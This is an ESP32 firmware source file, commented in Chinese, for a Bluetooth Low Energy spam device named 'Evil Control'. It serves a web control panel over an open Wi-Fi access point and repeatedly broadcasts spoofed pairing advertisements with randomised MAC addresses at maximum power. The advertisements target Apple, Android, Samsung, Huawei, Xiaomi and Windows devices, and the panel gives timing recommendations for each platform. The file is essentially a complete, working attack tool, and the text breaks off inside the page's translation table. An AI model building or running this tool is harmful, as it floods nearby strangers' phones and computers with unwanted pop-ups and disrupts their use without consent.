#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "freertos/event_groups.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "esp_random.h"
#include "esp_wifi.h"
#include "esp_mac.h"
#include "esp_http_server.h"
#include "led_strip.h"
#include "esp_bt.h"
#include "esp_timer.h"
#include "esp_pm.h"

// 兼容性定义
#ifndef ESP_BLE_PWR_TYPE_ADV
#define ESP_BLE_PWR_TYPE_ADV 0 
#endif
#ifndef ESP_PWR_LVL_P9
#define ESP_PWR_LVL_P9 7
#endif

// NimBLE Stack
#include "host/ble_hs.h"
#include "host/util/util.h"
#include "services/gap/ble_svc_gap.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"

#include "devices.h"

static const char *TAG = "EVIL_CONTROL";

// ================= 配置区域 =================
#define WIFI_SSID      "Evil-Control"
#define WIFI_PASS      "" 
#define MAX_STA_CONN   4
#define LED_GPIO       48 

#define DEFAULT_DELAY  150
#define MIN_DELAY      20
#define MAX_DELAY      1000

// 新增：性能优化配置
#define BLE_TASK_PRIORITY       (configMAX_PRIORITIES - 2)
#define BLE_TASK_STACK_SIZE     4096
#define JUICE_TASK_PRIORITY     (configMAX_PRIORITIES - 1)
#define JUICE_TASK_STACK_SIZE   6144
#define WATCHDOG_TIMEOUT_MS     5000

// 新增：内存优化 - 使用事件组替代多个volatile变量
#define ATTACKING_BIT           BIT0
#define LED_ENABLED_BIT         BIT1
#define RANDOM_MODE_BIT         BIT2
// ===========================================

typedef enum {
    TARGET_APPLE = 0,
    TARGET_ANDROID,
    TARGET_SAMSUNG,
    TARGET_HUAWEI,
    TARGET_XIAOMI,      // 新增
    TARGET_MICROSOFT    // 新增
} target_t;

// 优化后的全局状态结构
typedef struct {
    EventGroupHandle_t event_group;
    SemaphoreHandle_t config_mutex;
    int attack_delay_ms;
    target_t current_target;
    uint32_t packets_sent;
    uint32_t errors_count;
} app_state_t;

static app_state_t app_state = {0};
static led_strip_handle_t led_strip = NULL;
static TaskHandle_t juice_task_handle = NULL;

// ==================== 辅助函数 ====================

// 内联函数优化 - 减少函数调用开销
static inline bool is_attacking(void) {
    return (xEventGroupGetBits(app_state.event_group) & ATTACKING_BIT) != 0;
}

static inline bool is_led_enabled(void) {
    return (xEventGroupGetBits(app_state.event_group) & LED_ENABLED_BIT) != 0;
}

static inline bool is_random_mode(void) {
    return (xEventGroupGetBits(app_state.event_group) & RANDOM_MODE_BIT) != 0;
}

// 错误处理宏
#define CHECK_ERROR(x, msg) do { \
    esp_err_t err = (x); \
    if (err != ESP_OK) { \
        ESP_LOGE(TAG, "%s failed: %s", msg, esp_err_to_name(err)); \
        app_state.errors_count++; \
    } \
} while(0)

// --- LED 逻辑 (优化版) ---
void refresh_led_state(void) {
    if (!led_strip) return;

    uint8_t r = 0, g = 0, b = 0;
    
    if (!is_led_enabled()) {
        // LED 关闭
        r = g = b = 0;
    } else if (!is_attacking()) {
        // 紫色待机
        r = 15; g = 0; b = 15;
    } else {
        // 攻击模式
        if (is_random_mode()) {
            r = 0; g = 0; b = 25; // 蓝色随机
        } else {
            r = 0; g = 25; b = 0; // 绿色固定
        }
    }
    
    led_strip_set_pixel(led_strip, 0, r, g, b);
    led_strip_refresh(led_strip);
}

esp_err_t configure_led(void) {
    led_strip_config_t strip_config = {
        .strip_gpio_num = LED_GPIO,
        .max_leds = 1, 
    };
    led_strip_rmt_config_t rmt_config = {
        .resolution_hz = 10 * 1000 * 1000, 
        .flags.with_dma = false,
    };
    
    esp_err_t ret = led_strip_new_rmt_device(&strip_config, &rmt_config, &led_strip);
    if (ret == ESP_OK) {
        led_strip_clear(led_strip);
    }
    return ret;
}

// --- BLE 核心逻辑 (优化版) ---
void set_random_mac(void) {
    uint8_t addr[6];
    esp_fill_random(addr, 6);
    addr[0] |= 0xC0; // Random Static Address
    ble_hs_id_set_rnd(addr);
}

// 优化：使用 PROGMEM 减少 RAM 占用（已在 devices.h 中定义为 const）
// 优化：智能选择 Payload
esp_err_t perform_advertising_cycle(void) {
    const uint8_t *payload_data;
    size_t payload_len;
    
    // 使用互斥锁保护配置访问
    if (xSemaphoreTake(app_state.config_mutex, pdMS_TO_TICKS(10)) != pdTRUE) {
        return ESP_ERR_TIMEOUT;
    }
    
    target_t target = app_state.current_target;
    xSemaphoreGive(app_state.config_mutex);

    // 根据目标选择合适的 Payload
    switch (target) {
        case TARGET_APPLE: {
            // Apple 策略：交替发送设备和动作
            int device_type = esp_random() % 2;
            if (device_type == 0) {
                payload_data = DEVICES[esp_random() % DEVICES_COUNT];
                payload_len = 31;
            } else {
                payload_data = SHORT_DEVICES[esp_random() % SHORT_DEVICES_COUNT];
                payload_len = 23;
            }
            break;
        }
        case TARGET_ANDROID: {
            int idx = esp_random() % ANDROID_COUNT;
            payload_data = ANDROID_DEVICES[idx];
            payload_len = payload_data[3] + 4;
            break;
        }
        case TARGET_SAMSUNG: {
            int idx = esp_random() % SAMSUNG_COUNT;
            payload_data = SAMSUNG_DEVICES[idx];
            payload_len = payload_data[3] + 4;
            break;
        }
        case TARGET_HUAWEI: {
            int idx = esp_random() % HUAWEI_COUNT;
            payload_data = HUAWEI_DEVICES[idx];
            payload_len = payload_data[3] + 4;
            break;
        }
        case TARGET_XIAOMI: {
            // 新增: Xiaomi/MIUI
            int idx = esp_random() % XIAOMI_COUNT;
            payload_data = XIAOMI_DEVICES[idx];
            payload_len = payload_data[3] + 4;
            break;
        }
        case TARGET_MICROSOFT: {
            // 新增: Microsoft Swift Pair
            int idx = esp_random() % MICROSOFT_COUNT;
            payload_data = MICROSOFT_DEVICES[idx];
            payload_len = payload_data[3] + 4;
            break;
        }
        default:
            return ESP_ERR_INVALID_ARG;
    }

    set_random_mac();
    
    // 设置广播数据
    int rc = ble_gap_adv_set_data(payload_data, payload_len);
    if (rc != 0) {
        ESP_LOGE(TAG, "Failed to set adv data: %d", rc);
        return ESP_FAIL;
    }

    // 优化的广播参数
    struct ble_gap_adv_params adv_params = {
        .conn_mode = BLE_GAP_CONN_MODE_NON,
        .disc_mode = BLE_GAP_DISC_MODE_GEN,
        .itvl_min = 32,  // 20ms
        .itvl_max = 32,
    };

    rc = ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &adv_params, NULL, NULL);
    if (rc != 0) {
        ESP_LOGE(TAG, "Failed to start advertising: %d", rc);
        return ESP_FAIL;
    }
    
    app_state.packets_sent++;
    return ESP_OK;
}

// ==================== HTTP 服务器 (外部文件建议) ====================
// 注意：生产环境建议将 HTML 移到单独的文件或使用压缩存储
extern const char HTML_PAGE[];

esp_err_t root_handler(httpd_req_t *req) {
    return httpd_resp_send(req, HTML_PAGE, HTTPD_RESP_USE_STRLEN);
}

esp_err_t status_handler(httpd_req_t *req) {
    char resp[150];
    
    if (xSemaphoreTake(app_state.config_mutex, pdMS_TO_TICKS(50)) != pdTRUE) {
        httpd_resp_send_500(req);
        return ESP_FAIL;
    }
    
    snprintf(resp, sizeof(resp), 
        "{\"active\":%d,\"led\":%d,\"delay\":%d,\"rnd\":%d,\"target\":%d,\"packets\":%lu,\"errors\":%lu}", 
        is_attacking() ? 1 : 0,
        is_led_enabled() ? 1 : 0,
        app_state.attack_delay_ms,
        is_random_mode() ? 1 : 0,
        app_state.current_target,
        app_state.packets_sent,
        app_state.errors_count
    );
    
    xSemaphoreGive(app_state.config_mutex);
    
    httpd_resp_set_type(req, "application/json");
    return httpd_resp_send(req, resp, HTTPD_RESP_USE_STRLEN);
}

esp_err_t delay_handler(httpd_req_t *req) {
    char buf[32];
    if (httpd_req_get_url_query_str(req, buf, sizeof(buf)) == ESP_OK) {
        char val_str[10];
        if (httpd_query_key_value(buf, "val", val_str, sizeof(val_str)) == ESP_OK) {
            int new_val = atoi(val_str);
            new_val = (new_val < MIN_DELAY) ? MIN_DELAY : (new_val > MAX_DELAY) ? MAX_DELAY : new_val;
            
            if (xSemaphoreTake(app_state.config_mutex, pdMS_TO_TICKS(50)) == pdTRUE) {
                app_state.attack_delay_ms = new_val;
                xSemaphoreGive(app_state.config_mutex);
            }
        }
    }
    return httpd_resp_send(req, "OK", HTTPD_RESP_USE_STRLEN);
}

esp_err_t target_handler(httpd_req_t *req) {
    char buf[32];
    if (httpd_req_get_url_query_str(req, buf, sizeof(buf)) == ESP_OK) {
        char val_str[10];
        if (httpd_query_key_value(buf, "val", val_str, sizeof(val_str)) == ESP_OK) {
            int new_target = atoi(val_str);
            if (new_target >= 0 && new_target <= 5) {  // 修改: 0-5 而不是 0-3
                if (xSemaphoreTake(app_state.config_mutex, pdMS_TO_TICKS(50)) == pdTRUE) {
                    app_state.current_target = (target_t)new_target;
                    ESP_LOGI(TAG, "Target switched to: %d", new_target);
                    xSemaphoreGive(app_state.config_mutex);
                }
            }
        }
    }
    return httpd_resp_send(req, "OK", HTTPD_RESP_USE_STRLEN);
}

esp_err_t led_toggle_handler(httpd_req_t *req) {
    EventBits_t bits = xEventGroupGetBits(app_state.event_group);
    if (bits & LED_ENABLED_BIT) {
        xEventGroupClearBits(app_state.event_group, LED_ENABLED_BIT);
    } else {
        xEventGroupSetBits(app_state.event_group, LED_ENABLED_BIT);
    }
    refresh_led_state();
    const char *resp = is_led_enabled() ? "1" : "0";
    return httpd_resp_send(req, resp, HTTPD_RESP_USE_STRLEN);
}

esp_err_t start_fixed_handler(httpd_req_t *req) {
    xEventGroupClearBits(app_state.event_group, RANDOM_MODE_BIT);
    xEventGroupSetBits(app_state.event_group, ATTACKING_BIT);
    refresh_led_state();
    return httpd_resp_send(req, "{\"active\":1,\"rnd\":0}", HTTPD_RESP_USE_STRLEN);
}

esp_err_t start_rnd_handler(httpd_req_t *req) {
    xEventGroupSetBits(app_state.event_group, ATTACKING_BIT | RANDOM_MODE_BIT);
    refresh_led_state();
    return httpd_resp_send(req, "{\"active\":1,\"rnd\":1}", HTTPD_RESP_USE_STRLEN);
}

esp_err_t off_handler(httpd_req_t *req) {
    xEventGroupClearBits(app_state.event_group, ATTACKING_BIT | RANDOM_MODE_BIT);
    refresh_led_state();
    return httpd_resp_send(req, "{\"active\":0,\"rnd\":0}", HTTPD_RESP_USE_STRLEN);
}

void start_webserver(void) {
    httpd_config_t config = HTTPD_DEFAULT_CONFIG();
    config.max_uri_handlers = 12;
    config.lru_purge_enable = true;
    config.stack_size = 4096; // 优化栈大小
    httpd_handle_t server = NULL;

    if (httpd_start(&server, &config) == ESP_OK) {
        httpd_uri_t uris[] = {
            { .uri = "/", .method = HTTP_GET, .handler = root_handler },
            { .uri = "/status", .method = HTTP_GET, .handler = status_handler },
            { .uri = "/toggle_led", .method = HTTP_GET, .handler = led_toggle_handler },
            { .uri = "/set_delay", .method = HTTP_GET, .handler = delay_handler },
            { .uri = "/set_target", .method = HTTP_GET, .handler = target_handler },
            { .uri = "/start_fixed", .method = HTTP_GET, .handler = start_fixed_handler },
            { .uri = "/start_rnd", .method = HTTP_GET, .handler = start_rnd_handler },
            { .uri = "/off", .method = HTTP_GET, .handler = off_handler },
        };
        
        for (int i = 0; i < sizeof(uris) / sizeof(httpd_uri_t); i++) {
            CHECK_ERROR(httpd_register_uri_handler(server, &uris[i]), "Register URI");
        }
        
        ESP_LOGI(TAG, "UI Server running on port 80");
    } else {
        ESP_LOGE(TAG, "Failed to start HTTP server");
    }
}

// --- Wi-Fi 初始化 (优化版) ---
void wifi_init_softap(void) {
    CHECK_ERROR(esp_netif_init(), "Netif init");
    CHECK_ERROR(esp_event_loop_create_default(), "Event loop");
    
    esp_netif_create_default_wifi_ap();
    
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    CHECK_ERROR(esp_wifi_init(&cfg), "WiFi init");

    wifi_config_t wifi_config = {
        .ap = {
            .ssid = WIFI_SSID,
            .ssid_len = strlen(WIFI_SSID),
            .channel = 1,  // 优化：使用信道1避免与BLE（37/38/39）冲突
            .password = WIFI_PASS,
            .max_connection = MAX_STA_CONN,
            .authmode = WIFI_AUTH_OPEN,
        },
    };
    
    if (strlen(WIFI_PASS) > 0) {
        wifi_config.ap.authmode = WIFI_AUTH_WPA2_PSK;
    }

    CHECK_ERROR(esp_wifi_set_mode(WIFI_MODE_AP), "Set WiFi mode");
    CHECK_ERROR(esp_wifi_set_config(WIFI_IF_AP, &wifi_config), "Set WiFi config");
    
    // 优化：最小化 WiFi 功耗模式，减少对 BLE 的干扰
    CHECK_ERROR(esp_wifi_set_ps(WIFI_PS_MIN_MODEM), "Set WiFi PS");
    
    // 优化：降低 WiFi 发射功率，为 BLE 留出更多射频资源
    CHECK_ERROR(esp_wifi_set_max_tx_power(44), "Set WiFi power"); // 11dBm
    
    CHECK_ERROR(esp_wifi_start(), "WiFi start");
    ESP_LOGI(TAG, "AP Started: %s", WIFI_SSID);
}

// --- 核心任务 (高性能优化版) ---
void juice_task(void *param) {
    TickType_t last_wake_time = xTaskGetTickCount();
    
    // 设置最大 BLE 发射功率
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
    
    ESP_LOGI(TAG, "Juice task started on core %d", xPortGetCoreID());

    while (1) {
        if (is_attacking()) {
            // 1. 停止上一次广播
            if (ble_gap_adv_active()) {
                ble_gap_adv_stop();
                vTaskDelay(pdMS_TO_TICKS(2)); // 短暂延迟确保停止完成
            }

            // 2. 发起新广播
            esp_err_t ret = perform_advertising_cycle();
            if (ret != ESP_OK) {
                ESP_LOGW(TAG, "Advertising cycle failed");
                vTaskDelay(pdMS_TO_TICKS(10));
                continue;
            }
            
            // 3. 计算延迟
            int wait_ms;
            if (is_random_mode()) {
                // 优化的随机延迟范围
                wait_ms = (esp_random() % 80) + 40; // 40-120ms
            } else {
                if (xSemaphoreTake(app_state.config_mutex, 0) == pdTRUE) {
                    wait_ms = app_state.attack_delay_ms;
                    xSemaphoreGive(app_state.config_mutex);
                } else {
                    wait_ms = DEFAULT_DELAY;
                }
            }

            // 4. 使用精确延迟
            vTaskDelayUntil(&last_wake_time, pdMS_TO_TICKS(wait_ms));

        } else {
            // 待机状态
            if (ble_gap_adv_active()) {
                ble_gap_adv_stop();
            }
            vTaskDelay(pdMS_TO_TICKS(500));
            last_wake_time = xTaskGetTickCount();
        }
        
        // 喂狗（如果启用了任务看门狗）
        // esp_task_wdt_reset();
    }
}

// NimBLE 任务
void ble_host_task(void *param) {
    ESP_LOGI(TAG, "BLE host task started on core %d", xPortGetCoreID());
    nimble_port_run();
    nimble_port_freertos_deinit();
}

void on_sync(void) {
    ESP_LOGI(TAG, "BLE stack synced");
}

void app_main(void) {
    // 1. 初始化 NVS
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);

    // 2. 初始化状态管理
    app_state.event_group = xEventGroupCreate();
    app_state.config_mutex = xSemaphoreCreateMutex();
    app_state.attack_delay_ms = DEFAULT_DELAY;
    app_state.current_target = TARGET_APPLE;
    app_state.packets_sent = 0;
    app_state.errors_count = 0;
    
    // 默认启用 LED
    xEventGroupSetBits(app_state.event_group, LED_ENABLED_BIT);
    
    if (!app_state.event_group || !app_state.config_mutex) {
        ESP_LOGE(TAG, "Failed to create synchronization objects");
        return;
    }

    // 3. 配置 LED
    if (configure_led() == ESP_OK) {
        refresh_led_state();
    } else {
        ESP_LOGW(TAG, "LED configuration failed, continuing without LED");
    }

    // 4. 启动 WiFi 和 Web 服务器
    wifi_init_softap();
    start_webserver();

    // 5. 初始化 BLE
    CHECK_ERROR(nimble_port_init(), "NimBLE init");
    ble_hs_cfg.sync_cb = on_sync;
    nimble_port_freertos_init(ble_host_task);

    // 6. 创建攻击任务（绑定到 Core 1 以避免与 WiFi 冲突）
    BaseType_t task_ret = xTaskCreatePinnedToCore(
        juice_task,
        "juice",
        JUICE_TASK_STACK_SIZE,
        NULL,
        JUICE_TASK_PRIORITY,
        &juice_task_handle,
        1  // 固定到 Core 1
    );
    
    if (task_ret != pdPASS) {
        ESP_LOGE(TAG, "Failed to create juice task");
    }
    
    ESP_LOGI(TAG, "System initialized successfully");
    ESP_LOGI(TAG, "Free heap: %lu bytes", esp_get_free_heap_size());
}

// HTML 页面（建议后续移到单独文件）
const char HTML_PAGE[] = 
"<!DOCTYPE html>"
"<html lang='en'>"
"<head>"
"<meta charset='UTF-8'>"
"<meta name='viewport' content='width=device-width,initial-scale=1.0,user-scalable=no'>"
"<title>Evil Controller Pro</title>"
"<style>"
    // === 基础样式 ===
    "body{"
        "background:linear-gradient(135deg,#667eea 0%,#764ba2 100%);"
        "color:#fff;"
        "font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;"
        "margin:0;"
        "display:flex;"
        "flex-direction:column;"
        "align-items:center;"
        "justify-content:center;"
        "min-height:100vh;"
        "position:relative;"
        "padding:20px;"
        "box-sizing:border-box"
    "}"
    
    ".container{"
        "text-align:center;"
        "width:100%;"
        "max-width:420px;"
        "background:rgba(255,255,255,0.1);"
        "backdrop-filter:blur(10px);"
        "border-radius:24px;"
        "padding:30px 20px;"
        "box-shadow:0 8px 32px rgba(0,0,0,0.3)"
    "}"
    
    // === 标题样式 ===
    "h1{"
        "font-weight:700;"
        "font-size:28px;"
        "letter-spacing:3px;"
        "margin:0 0 10px;"
        "background:linear-gradient(45deg,#fff,#f0f0f0);"
        "-webkit-background-clip:text;"
        "-webkit-text-fill-color:transparent;"
        "text-shadow:0 2px 10px rgba(0,0,0,0.2)"
    "}"
    
    // === 状态指示器 ===
    "#status-badge{"
        "display:inline-flex;"
        "align-items:center;"
        "padding:8px 16px;"
        "background:rgba(255,255,255,0.2);"
        "border-radius:20px;"
        "margin-bottom:25px;"
        "transition:all 0.3s ease"
    "}"
    
    "#status-text{"
        "font-size:13px;"
        "font-weight:600;"
        "text-transform:uppercase;"
        "letter-spacing:1.5px"
    "}"
    
    ".indicator{"
        "height:10px;"
        "width:10px;"
        "background:#444;"
        "border-radius:50%;"
        "display:inline-block;"
        "margin-right:10px;"
        "transition:all 0.3s ease"
    "}"
    
    ".active-fixed .indicator{"
        "background:#00ff00;"
        "box-shadow:0 0 15px #00ff00,0 0 30px rgba(0,255,0,0.5);"
        "animation:pulse 1.5s infinite"
    "}"
    
    ".active-rnd .indicator{"
        "background:#00bfff;"
        "box-shadow:0 0 15px #00bfff,0 0 30px rgba(0,191,255,0.5);"
        "animation:pulse-fast 0.8s infinite"
    "}"
    
    ".standby .indicator{"
        "background:#9b59b6;"
        "box-shadow:0 0 8px rgba(155,89,182,0.6)"
    "}"
    
    // === 动画 ===
    "@keyframes pulse{"
        "0%,100%{transform:scale(1);opacity:1}"
        "50%{transform:scale(1.2);opacity:0.8}"
    "}"
    
    "@keyframes pulse-fast{"
        "0%,100%{transform:scale(1);opacity:1}"
        "50%{transform:scale(1.3);opacity:0.6}"
    "}"
    
    // === 控制面板样式 ===
    ".control-box{"
        "margin:15px 0;"
        "padding:18px;"
        "background:rgba(255,255,255,0.15);"
        "border-radius:16px;"
        "backdrop-filter:blur(5px);"
        "border:1px solid rgba(255,255,255,0.2);"
        "transition:transform 0.2s ease"
    "}"
    
    ".control-box:hover{"
        "transform:translateY(-2px);"
        "background:rgba(255,255,255,0.2)"
    "}"
    
    ".control-title{"
        "font-size:12px;"
        "font-weight:600;"
        "text-transform:uppercase;"
        "letter-spacing:1px;"
        "color:rgba(255,255,255,0.8);"
        "margin-bottom:12px;"
        "text-align:left"
    "}"
    
    ".slider-label{"
        "display:flex;"
        "justify-content:space-between;"
        "align-items:center;"
        "color:#fff;"
        "font-size:14px;"
        "margin-bottom:12px;"
        "font-weight:500"
    "}"
    
    // === 平台选择器样式 ===
    "select{"
        "width:100%;"
        "padding:14px 16px;"
        "border-radius:12px;"
        "background:rgba(255,255,255,0.9);"
        "color:#333;"
        "border:2px solid rgba(255,255,255,0.3);"
        "font-size:15px;"
        "font-weight:600;"
        "outline:none;"
        "cursor:pointer;"
        "transition:all 0.3s ease;"
        "appearance:none;"
        "background-image:url('data:image/svg+xml;utf8,<svg fill=\"%23333\" height=\"24\" viewBox=\"0 0 24 24\" width=\"24\" xmlns=\"http://www.w3.org/2000/svg\"><path d=\"M7 10l5 5 5-5z\"/></svg>');"
        "background-repeat:no-repeat;"
        "background-position:right 10px center;"
        "padding-right:40px"
    "}"
    
    "select:hover{"
        "background:rgba(255,255,255,1);"
        "border-color:rgba(255,255,255,0.5);"
        "transform:translateY(-1px)"
    "}"
    
    "select:focus{"
        "border-color:#00bfff;"
        "box-shadow:0 0 0 3px rgba(0,191,255,0.3)"
    "}"
    
    "option{"
        "padding:10px;"
        "background:#fff;"
        "color:#333"
    "}"
    
    // === 推荐提示样式 ===
    ".recommendation{"
        "display:flex;"
        "align-items:center;"
        "justify-content:space-between;"
        "margin-top:8px;"
        "padding:10px 14px;"
        "background:rgba(0,191,255,0.2);"
        "border-radius:10px;"
        "font-size:12px;"
        "border-left:3px solid #00bfff"
    "}"
    
    ".rec-icon{"
        "font-size:16px;"
        "margin-right:8px"
    "}"
    
    ".rec-text{"
        "flex:1;"
        "text-align:left;"
        "font-weight:500"
    "}"
    
    ".rec-badge{"
        "background:rgba(255,255,255,0.3);"
        "padding:4px 10px;"
        "border-radius:12px;"
        "font-size:11px;"
        "font-weight:700;"
        "white-space:nowrap"
    "}"
    
    // === 滑块样式 ===
    "input[type=range]{"
        "width:100%;"
        "-webkit-appearance:none;"
        "background:transparent;"
        "height:6px;"
        "border-radius:3px;"
        "outline:none"
    "}"
    
    "input[type=range]::-webkit-slider-track{"
        "width:100%;"
        "height:6px;"
        "background:rgba(255,255,255,0.3);"
        "border-radius:3px"
    "}"
    
    "input[type=range]::-webkit-slider-thumb{"
        "-webkit-appearance:none;"
        "height:22px;"
        "width:22px;"
        "border-radius:50%;"
        "background:linear-gradient(135deg,#00b09b,#96c93d);"
        "cursor:pointer;"
        "margin-top:-8px;"
        "box-shadow:0 2px 8px rgba(0,0,0,0.3);"
        "transition:transform 0.2s ease"
    "}"
    
    "input[type=range]::-webkit-slider-thumb:hover{"
        "transform:scale(1.2)"
    "}"
    
    "input[type=range]::-webkit-slider-thumb:active{"
        "transform:scale(1.1)"
    "}"
    
    // === 按钮样式 ===
    ".btn{"
        "display:block;"
        "width:100%;"
        "padding:16px;"
        "margin:10px 0;"
        "border:none;"
        "border-radius:14px;"
        "font-size:16px;"
        "font-weight:700;"
        "cursor:pointer;"
        "transition:all 0.3s ease;"
        "box-shadow:0 4px 15px rgba(0,0,0,0.2);"
        "-webkit-tap-highlight-color:transparent;"
        "text-transform:uppercase;"
        "letter-spacing:1px;"
        "position:relative;"
        "overflow:hidden"
    "}"
    
    ".btn:before{"
        "content:'';"
        "position:absolute;"
        "top:50%;"
        "left:50%;"
        "width:0;"
        "height:0;"
        "border-radius:50%;"
        "background:rgba(255,255,255,0.3);"
        "transform:translate(-50%,-50%);"
        "transition:width 0.6s,height 0.6s"
    "}"
    
    ".btn:active:before{"
        "width:300px;"
        "height:300px"
    "}"
    
    ".btn:active{"
        "transform:scale(0.96)"
    "}"
    
    ".btn-fixed{"
        "background:linear-gradient(135deg,#00b09b,#96c93d);"
        "color:#fff"
    "}"
    
    ".btn-rnd{"
        "background:linear-gradient(135deg,#2980b9,#6dd5fa);"
        "color:#fff"
    "}"
    
    ".btn-off{"
        "background:linear-gradient(135deg,#8e44ad,#c0392b);"
        "color:#fff"
    "}"
    
    ".btn-led{"
        "background:linear-gradient(135deg,#f39c12,#d35400);"
        "color:#fff"
    "}"
    
    ".btn:hover{"
        "box-shadow:0 6px 20px rgba(0,0,0,0.3);"
        "transform:translateY(-2px)"
    "}"
    
    // === 统计信息样式 ===
    ".stats{"
        "display:flex;"
        "justify-content:space-around;"
        "margin-top:20px;"
        "padding:15px;"
        "background:rgba(0,0,0,0.2);"
        "border-radius:12px"
    "}"
    
    ".stat-item{"
        "text-align:center"
    "}"
    
    ".stat-value{"
        "font-size:24px;"
        "font-weight:700;"
        "color:#00ff00;"
        "text-shadow:0 0 10px rgba(0,255,0,0.5)"
    "}"
    
    ".stat-label{"
        "font-size:11px;"
        "color:rgba(255,255,255,0.7);"
        "text-transform:uppercase;"
        "margin-top:4px;"
        "letter-spacing:0.5px"
    "}"
    
    // === 语言切换按钮 ===
    ".lang-switch{"
        "position:absolute;"
        "top:20px;"
        "right:20px;"
        "background:rgba(255,255,255,0.2);"
        "backdrop-filter:blur(10px);"
        "border:1px solid rgba(255,255,255,0.3);"
        "color:#fff;"
        "padding:8px 16px;"
        "border-radius:20px;"
        "cursor:pointer;"
        "font-size:12px;"
        "font-weight:600;"
        "transition:all 0.3s ease"
    "}"
    
    ".lang-switch:hover{"
        "background:rgba(255,255,255,0.3);"
        "transform:translateY(-2px)"
    "}"
    
    // === 响应式设计 ===
    "@media (max-width:480px){"
        ".container{padding:20px 15px}"
        "h1{font-size:24px}"
        ".btn{padding:14px;font-size:14px}"
    "}"
"</style>"
"</head>"
"<body>"
    "<button class='lang-switch' onclick='toggleLang()'>EN / 中文</button>"
    
    "<div class='container'>"
        "<h1 data-key='title'>EVIL CONTROL PRO</h1>"
        
        // === 状态指示器 ===
        "<div id='status-badge' class='standby'>"
            "<span class='indicator'></span>"
            "<span id='status-text' data-key='st_standby'>SYSTEM STANDBY</span>"
        "</div>"
        
        // === 平台选择 ===
        "<div class='control-box'>"
            "<div class='control-title' data-key='target_title'>🎯 TARGET SYSTEM</div>"
            "<select id='target-select' onchange='setTarget(this.value)'>"
                "<option value='0'>🍎 Apple (iOS/macOS)</option>"
                "<option value='1'>🤖 Android (Google)</option>"
                "<option value='2'>📱 Samsung Galaxy</option>"
                "<option value='3'>📲 Huawei (HarmonyOS)</option>"
                "<option value='4'>🔶 Xiaomi (MIUI)</option>"
                "<option value='5'>🪟 Windows (Swift Pair)</option>"
            "</select>"
            
            // === 推荐提示 ===
            "<div class='recommendation' id='recommendation'>"
                "<span class='rec-icon'>💡</span>"
                "<span class='rec-text' id='rec-text' data-key='rec_apple'>Fast random mode recommended</span>"
                "<span class='rec-badge' id='rec-badge'>40-120ms</span>"
            "</div>"
        "</div>"
        
        // === 延迟控制 ===
        "<div class='control-box'>"
            "<div class='slider-label'>"
                "<span data-key='slider_label'>DELAY (ms)</span>"
                "<span id='delay-val' style='font-size:18px;font-weight:700;color:#00ff00'>150</span>"
            "</div>"
            "<input type='range' id='delay-slider' min='20' max='1000' step='10' value='150' "
                "oninput='onSliderChange(this.value)' onchange='sendDelay(this.value)'>"
            "<div style='display:flex;justify-content:space-between;font-size:10px;color:rgba(255,255,255,0.6);margin-top:5px'>"
                "<span>20ms</span>"
                "<span>500ms</span>"
                "<span>1000ms</span>"
            "</div>"
        "</div>"
        
        // === 控制按钮 ===
        "<button class='btn btn-fixed' onclick='startFixed()' data-key='btn_fixed'>"
            "▶ START FIXED"
        "</button>"
        
        "<button class='btn btn-rnd' onclick='startRandom()' data-key='btn_random'>"
            "🎲 START RANDOM"
        "</button>"
        
        "<button class='btn btn-off' onclick='stopAttack()' data-key='btn_stop'>"
            "⏹ STOP"
        "</button>"
        
        "<button class='btn btn-led' onclick='toggleLED()' data-key='btn_led'>"
            "💡 TOGGLE LED"
        "</button>"
        
        // === 统计信息 ===
        "<div class='stats'>"
            "<div class='stat-item'>"
                "<div class='stat-value' id='packets'>0</div>"
                "<div class='stat-label' data-key='stat_packets'>PACKETS</div>"
            "</div>"
            "<div class='stat-item'>"
                "<div class='stat-value' id='errors' style='color:#ff6b6b'>0</div>"
                "<div class='stat-label' data-key='stat_errors'>ERRORS</div>"
            "</div>"
            "<div class='stat-item'>"
                "<div class='stat-value' id='uptime'>00:00</div>"
                "<div class='stat-label' data-key='stat_uptime'>UPTIME</div>"
            "</div>"
        "</div>"
    "</div>"
    
    "<script>"
        // === 全局变量 ===
        "let lang='en';"
        "let startTime=null;"
        "let uptimeInterval=null;"
        
        // === 平台配置 ===
        "const platformConfig={"
            "0:{" // Apple
                "name:'Apple',"
                "delay:60,"
                "mode:'random',"
                "range:'40-120ms',"
                "icon:'🍎',"
                "color:'#00b09b'"
            "},"
            "1:{" // Android
                "name:'Android',"
                "delay:150,"
                "mode:'fixed',"
                "range:'100-200ms',"
                "icon:'🤖',"
                "color:'#2980b9'"
            "},"
            "2:{" // Samsung
                "name:'Samsung',"
                "delay:150,"
                "mode:'fixed',"
                "range:'120-180ms',"
                "icon:'📱',"
                "color:'#667eea'"
            "},"
            "3:{" // Huawei
                "name:'Huawei',"
                "delay:150,"
                "mode:'fixed',"
                "range:'150ms',"
                "icon:'📲',"
                "color:'#8e44ad'"
            "},"
            "4:{" // Xiaomi
                "name:'Xiaomi',"
                "delay:120,"
                "mode:'random',"
                "range:'80-150ms',"
                "icon:'🔶',"
                "color:'#f39c12'"
            "},"
            "5:{" // Microsoft
                "name:'Windows',"
                "delay:200,"
                "mode:'fixed',"
                "range:'180-250ms',"
                "icon:'🪟',"
                "color:'#3498db'"
            "}"
        "};"
        
        // === 翻译字典 ===
        "const translations={"
            "title:{'en':'EVIL CONTROL PRO','zh':'邪恶控制台 专业版'},"
            "st_standby:{'en':'SYSTEM STANDBY','zh':'系统待机'},"
            "st_attacking_fixed:{'en':'ATTACKING: FIXED','zh':'攻击中：固定模式'},"
            "st_attacking_random:{'en':'ATTACKING: RANDOM','zh':'攻击中：随机模式'},"
            "target_title:{'en':'🎯 TARGET SYSTEM','zh':'🎯 目标系统'},"
